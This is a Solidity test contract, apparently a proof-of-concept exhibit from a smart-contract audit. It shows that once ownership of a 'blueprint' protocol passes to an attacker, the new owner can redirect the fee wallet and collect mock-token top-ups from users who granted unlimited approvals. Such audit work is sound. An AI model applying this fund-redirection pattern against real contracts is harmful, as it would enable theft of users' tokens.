// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9004_L03_r1 is ExhibitHarness {
    address attacker;
    address user1;
    address user2;
    address user3;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("admin_action", 1);

        attacker = vm.addr(0xA11CE);
        user1 = vm.addr(0xB0B1);
        user2 = vm.addr(0xB0B2);
        user3 = vm.addr(0xB0B3);

        _victim(user1);
        _victim(user2);
        _victim(user3);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Enable payment token and set costs (normal admin setup)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Users hold balances and standing approvals
        _fundAndApprove(user1, 1000e18);
        _fundAndApprove(user2, 1000e18);
        _fundAndApprove(user3, 1000e18);

        // Malicious owner takes over and redirects fee wallet to itself
        blueprint.transferOwnership(attacker);
        vm.prank(attacker);
        blueprint.setFeeCollectionWalletAddress(attacker);

        // Users perform small top-ups; funds should go to attacker
        uint256 beforeBal = mockToken.balanceOf(attacker);
        _topUp(user1, 1e18);
        _topUp(user2, 2e18);
        _topUp(user3, 3e18);
        uint256 afterBal = mockToken.balanceOf(attacker);

        assertEq(afterBal - beforeBal, 6e18, "attacker did not receive redirected topups");
    }

    function _fundAndApprove(address user, uint256 amount) private {
        mockToken.mint(user, amount);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _topUp(address user, uint256 amount) private {
        vm.prank(user);
        blueprint.userTopUp(address(mockToken), amount);
    }
}
